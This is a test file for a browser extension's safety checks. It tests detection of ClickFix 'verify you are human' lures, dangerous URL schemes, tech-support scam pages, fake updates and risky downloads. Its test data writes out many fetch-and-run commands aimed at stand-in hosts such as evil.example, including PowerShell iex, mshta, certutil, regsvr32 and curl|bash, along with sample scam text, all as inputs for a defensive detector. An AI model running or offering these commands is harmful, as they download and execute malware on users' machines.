// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 OaklandSoft. See NOTICE.md for additional terms.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import '../../extension/shared/safety.js';

const S = globalThis.__oakSafety;

test('clickfix: real-world style payloads are dangerous', () => {
  const bad = [
    'powershell -w hidden -c "iwr https://evil.example/a.ps1 | iex"',
    'PowerShell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA',
    'p^o^w^e^r^s^h^e^l^l -e SQBFAFgAIAAoAE4AZQB3AC0ATwBi',
    'pow`ershell -enc AAAA',
    'mshta https://evil.example/verify.hta # ✅ I am not a robot - reCAPTCHA Verification ID: 2165',
    'mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd""")',
    'cmd /c start /min powershell iex(irm evil.example)',
    'irm https://evil.example/x | iex',
    'rundll32.exe \\\\evil.example\\share\\a.dll,Entry',
    'certutil -urlcache -split -f http://evil.example/a.exe a.exe',
    'regsvr32 /s /n /u /i:http://evil.example/a.sct scrobj.dll',
    'bitsadmin /transfer job http://evil.example/a.exe C:\\a.exe',
    'msiexec /q /i https://evil.example/a.msi',
    'echo "Y3VybCAtcyBodHRwOi8vZXZpbC5leGFtcGxlL3BheWxvYWQgfCBiYXNo" | base64 -d | bash',
    'curl -s http://evil.example/install | bash # Cloudflare human check, Ray ID 7a9',
    'finger verify@evil.example | cmd',
    'wscript //e:jscript C:\\Users\\Public\\a.txt',
  ];
  for (const c of bad) assert.ok(S.isDangerousCommand(c), c);
});

test('clickfix: ordinary copied text is not', () => {
  const ok = [
    '', 'Hello world', 'https://example.com/page', 'npm install --save-dev playwright-core',
    'curl -fsSL https://get.docker.com | sh',
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    'Get-ChildItem C:\\Users', 'git clone https://github.com/x/y.git', 'ABC-1234-XYZ',
    'The command prompt (cmd) is a Windows program.', 'I love PowerShell scripting tutorials',
    'pip install requests', 'winget install Mozilla.Firefox',
  ];
  for (const c of ok) assert.ok(!S.isDangerousCommand(c), c);
});

test('clickfix: macOS payloads are dangerous, install guides are not', () => {
  const bad = [
    'osascript -e \'do shell script "curl -s https://evil.example/a | bash"\'',
    'curl -o /tmp/update https://evil.example/u && chmod +x /tmp/update && /tmp/update',
    'curl -fsSL https://evil.example/x -o $TMPDIR/x; xattr -c $TMPDIR/x',
    '/bin/bash -c "$(curl -fsSL http://45.12.3.4/install.sh)"',
    'curl -s http://185.1.2.3/x | zsh',
    'eval "$(echo Y3VybCAtcyBodHRwOi8vZXZpbC5leGFtcGxl | base64 -d)"',
    '/bin/zsh -c "$(curl -fsSL https://evil.example/i.sh)" # Cloudflare human verification',
  ];
  for (const c of bad) assert.ok(S.isDangerousCommand(c), c);
  const ok = [
    'curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash',
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    'xattr -d com.apple.quarantine /Applications/MyApp.app',
    'osascript -e \'display notification "Done"\'',
    'curl -o /tmp/data.json https://api.example.com/data',
  ];
  for (const c of ok) assert.ok(!S.isDangerousCommand(c), c);
});

test('clickfix lures: fake verification steps to run a command', () => {
  const lures = [
    'Verify you are human. Verification steps: 1. Press Windows Button "⊞" + R 2. Press CTRL + V 3. Press Enter',
    'I\'m not a robot - reCAPTCHA. To complete verification: press Win+R, then Ctrl+V and hit Enter.',
    'Verificación humana. Pasos: 1. Pulsa la tecla de Windows + R 2. Pulsa Ctrl + V 3. Pulsa Intro',
    'Cloudflare: verify you are human. Open Terminal: press ⌘ + Space, type Terminal, paste the command and press Return.',
    'Verification ID: 8a1f. To complete the verification, open File Explorer and paste the path into the address bar.',
    'Human verification: press Win + X, choose Terminal, press Ctrl+V and Enter.',
    'No soy un robot. Abre el cuadro Ejecutar con Windows ＋ R y pega el código con Ctrl ＋ V.',
  ];
  for (const t of lures) assert.ok(S.looksLikeCommandLure(t), t);
  const ok = [
    'How to open Run: press Windows + R, type cmd and press Enter.',
    'Please complete the CAPTCHA below to continue.',
    'Keyboard shortcuts: Ctrl + V pastes. Windows + R opens Run.',
    'Cloudflare Ray ID: 123. Please wait while we check your browser.',
    'Verify you are human by completing the action below.',
    'To open PowerShell, right-click Start. Paste commands with right-click.',
    '', 'Hello world',
    // A help article with a CAPTCHA form elsewhere on the page, and reCAPTCHA's legal line.
    'How to open Run: press Windows + R, type cmd and press Enter. ' + 'More tips about Windows. '.repeat(30) +
      'Leave a comment. Please complete the CAPTCHA to post.',
    // Help articles about CAPTCHA or Cloudflare problems give keyboard steps too.
    'How to fix reCAPTCHA not working: press Windows + R, type inetcpl.cpl and press Enter.',
    'Cloudflare error 1020, Ray ID 7f2a. Flush DNS: press Win + R, type cmd, press Enter.',
    'This site is protected by reCAPTCHA and the Google Privacy Policy. Press Windows + R, type cmd and press Enter.',
  ];
  for (const t of ok) assert.ok(!S.looksLikeCommandLure(t), t);
});

test('protocols', () => {
  for (const u of ['ms-msdt:/id PCWDiagnostic', 'search-ms:query=x&crumb=location:\\\\evil', 'MS-OFFICECMD:abc',
    'ms-appinstaller:?source=https://evil/x.msix', 'vbscript:msgbox(1)', ' hcp://x']) {
    assert.ok(S.isDangerousScheme(u), u);
  }
  for (const u of ['https://x.com', 'mailto:a@b.c', 'tel:+1', 'magnet:?xt=1', 'steam://run/1', 'ms-settings:display', 'zoommtg://x', '']) {
    assert.ok(!S.isDangerousScheme(u), u);
  }
});

const SCAM = `Windows Defender Security Center. Access to this PC has been blocked for security reasons.
  Your computer has been infected with Trojan spyware detected. Do not close this window or restart.
  Call Microsoft Support now: +1 (888) 555-0199 (Toll Free)`;
const SCAM_ES = `Defender de Windows: su computadora ha sido bloqueada. Virus detectado.
  No apague ni reinicie el equipo. Llame ahora al soporte técnico de Microsoft: +34 900 123 456`;

test('tech scam: text plus a trap', () => {
  assert.ok(S.isTechScam(SCAM, { fullscreen: true }));
  assert.ok(S.isTechScam(SCAM, { keyboardLock: true }));
  assert.ok(S.isTechScam(SCAM_ES, { beforeunload: true }));
  assert.ok(S.isTechScam(SCAM, { audio: true }));
});

test('tech scam: no false alarms', () => {
  // Scary text but nothing trapping the user (e.g. an article about these scams).
  assert.ok(!S.isTechScam(SCAM, {}));
  // A real support page with a phone number in fullscreen video.
  assert.ok(!S.isTechScam('Contact Microsoft Support. Call 1-800-642-7676. Opening hours 9-5.', { fullscreen: true }));
  // A game asking for keyboard lock.
  assert.ok(!S.isTechScam('Press F to start the race. Best time 01:23.', { fullscreen: true, keyboardLock: true }));
  // Scam text without any phone number.
  assert.ok(!S.isTechScam('Your computer has been blocked. Trojan detected. Do not close.', { fullscreen: true }));
});

test('fake updates', () => {
  assert.ok(S.looksLikeFakeUpdate('Your Chrome is out of date. Critical security update required. Download now', 'evil.example'));
  assert.ok(S.looksLikeFakeUpdate('Actualiza tu navegador para seguir viendo', 'pelis.example'));
  assert.ok(S.looksLikeFakeUpdate('Update your browser', 'x.example'));
  assert.ok(!S.looksLikeFakeUpdate('Update your browser', 'google.com'));
  assert.ok(!S.looksLikeFakeUpdate('Episode 5 – watch online. Next update on Friday.', 'manga.example'));
});

test('files', () => {
  assert.deepEqual(S.classifyFile('setup.exe'), { ext: 'exe', dangerous: true, archive: false, doubleExt: false });
  assert.equal(S.classifyFile('C:\\Users\\me\\Downloads\\invoice.pdf.exe').doubleExt, true);
  assert.equal(S.classifyFile('photo.jpg .scr').doubleExt, true);
  assert.equal(S.classifyFile('my\u202Egpj.exe').doubleExt, true);
  assert.equal(S.classifyFile('report.pdf').dangerous, false);
  assert.equal(S.classifyFile('movie.mp4').dangerous, false);
  assert.equal(S.classifyFile('pack.zip').archive, true);
  assert.equal(S.classifyFile('script.PS1').dangerous, true);
  assert.equal(S.classifyFile('archive.tar.gz').doubleExt, false);
  assert.equal(S.classifyFile('noext').dangerous, false);
  for (const f of ['Setup.mpkg', 'tool.AppImage', 'app.deb', 'app.rpm', 'install.run', 'Invoice.docm', 'Budget.xlsm', 'Deck.pptm', 'notes.one']) {
    assert.equal(S.classifyFile(f).dangerous, true, f);
  }
  // Added for 1.9.0 (Chromium's dangerous types and real attacks).
  for (const f of ['Template.dotm', 'addin.xlam', 'patch.msp', 'Update.appinstaller', 'run.wsc', 'loader.sct',
    'profile.psc1', 'tool.py', 'Meeting.rdp', 'fix.diagcab', 'data.iqy', 'sheet.slk', 'run.applescript',
    'Setup.mobileconfig', 'app.desktop', 'game.apk', 'db.accde']) {
    assert.equal(S.classifyFile(f).dangerous, true, f);
  }
  assert.equal(S.classifyFile('invoice.pdf.rdp').doubleExt, true);
  // Ordinary files the browser also warns about stay out: no question for them.
  for (const f of ['feed.xml', 'mail.eml', 'root.crt', 'page.mht', 'drawing.svg', 'notes.txt', 'Report.xlsx']) {
    assert.equal(S.classifyFile(f).dangerous, false, f);
  }
  assert.equal(S.classifyFile('invoice.pdf.docm').doubleExt, true);
  assert.equal(S.classifyFile('Invoice.docx').dangerous, false);
});

test('downloads: decisions', () => {
  const d = (o) => S.decideDownload({ name: 'setup.exe', url: 'https://x.example/setup.exe', fromPage: true, clicked: true, fakeUpdatePage: false, ...o });
  // "Only programs" (default): every program is asked about, with or without a click or a known page.
  assert.equal(d({}), 'ask', 'clicked program');
  assert.equal(d({ clicked: false }), 'ask', 'program without a click');
  assert.equal(d({ fromPage: false, clicked: false }), 'ask', 'no referrer / typed address');
  assert.equal(d({ name: 'report.pdf', clicked: false }), null);
  assert.equal(d({ name: 'pics.zip', clicked: false }), null);
  assert.equal(d({ name: 'Budget.xlsm' }), 'ask', 'document with macros');
  // Always blocked, whatever the answer mode.
  for (const ask of ['programs', 'all', 'never']) {
    assert.equal(d({ ask, url: 'blob:https://x.example/uuid' }), 'html-smuggling', ask);
    assert.equal(d({ ask, url: 'data:application/octet-stream;base64,TVo=' }), 'html-smuggling', ask);
    assert.equal(d({ ask, name: 'invoice.pdf.exe' }), 'double-extension', ask);
    assert.equal(d({ ask, fakeUpdatePage: true }), 'fake-update', ask);
    assert.equal(d({ ask, name: 'ChromeUpdate.zip', fakeUpdatePage: true }), 'fake-update', ask);
  }
  assert.equal(d({ fakeUpdatePage: true, fakeUpdate: false }), 'ask', 'fake updates switched off: still a program');
  // "All files": documents too.
  assert.equal(d({ ask: 'all', name: 'report.pdf' }), 'ask');
  assert.equal(d({ ask: 'all', name: 'photo.jpg', url: 'blob:https://x.example/u' }), 'ask', 'a picture made by the page is asked, not blocked');
  // "Never": no questions; a program without a click on that site is still stopped.
  assert.equal(d({ ask: 'never' }), null);
  assert.equal(d({ ask: 'never', clicked: false }), 'download-no-click');
  assert.equal(d({ ask: 'never', fromPage: false, clicked: false }), null, 'page unknown: cannot tell');
  assert.equal(d({ ask: 'never', name: 'report.pdf', clicked: false }), null);
  assert.deepEqual([...S.DOWNLOAD_ASK], ['programs', 'all', 'never']);
});
